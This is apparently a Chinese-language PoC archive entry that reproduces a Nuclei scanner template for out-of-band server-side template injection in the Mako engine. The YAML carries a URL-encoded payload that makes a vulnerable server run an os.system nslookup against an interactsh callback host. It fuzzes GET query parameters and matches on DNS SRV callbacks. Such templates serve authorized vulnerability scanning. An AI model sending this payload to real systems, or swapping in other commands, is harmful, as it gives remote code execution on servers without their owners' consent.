---
title: 'mako-oob: Mako - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: mako-oob
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/mako-oob.yaml
biupoc_url: https://poc.biu.life/ti/wlvZAQYxmOVtvjpDitNnVK1HHPASRSF_1H2CbD_kdnNU-JItU9GjNGtY-CnqBGYhU5vtmFRlFgEoNnfxgY3aYP7h80fP
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/mako-oob.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://github.com/projectdiscovery/nuclei-templates
- https://portswigger.net/research/server-side-template-injection
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-python-mako
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://medium.com/@pavanboss/ssti-server-side-template-injection-4514a05d34fa
---

# mako-oob: Mako - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wlvZAQYxmOVtvjpDitNnVK1HHPASRSF_1H2CbD_kdnNU-JItU9GjNGtY-CnqBGYhU5vtmFRlFgEoNnfxgY3aYP7h80fP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mako-oob
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: mako-oob

info:
  name: Mako - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://www.makotemplates.org/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "%24%7Bself.__init__.__globals__%5B%27util%27%5D.os.system%28%27nslookup%20-type%3DSRV%20{{interactsh-url}}%27%29%7D"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 490a0046304402204970d17ec35469391ae17dfe8ad7bfce1c59136d19703d5f6ce76438c69c5b7102203072e91a126318b0e65565ca7c6a454cd4ea04c3df22938f24ca9f760d1432d5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mako-oob-mako-out-of-band-template-injection.yaml`](../../pocs/2025/2025_mako-oob-mako-out-of-band-template-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/mako-oob.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://github.com/projectdiscovery/nuclei-templates
- https://portswigger.net/research/server-side-template-injection
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-python-mako
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://medium.com/@pavanboss/ssti-server-side-template-injection-4514a05d34fa
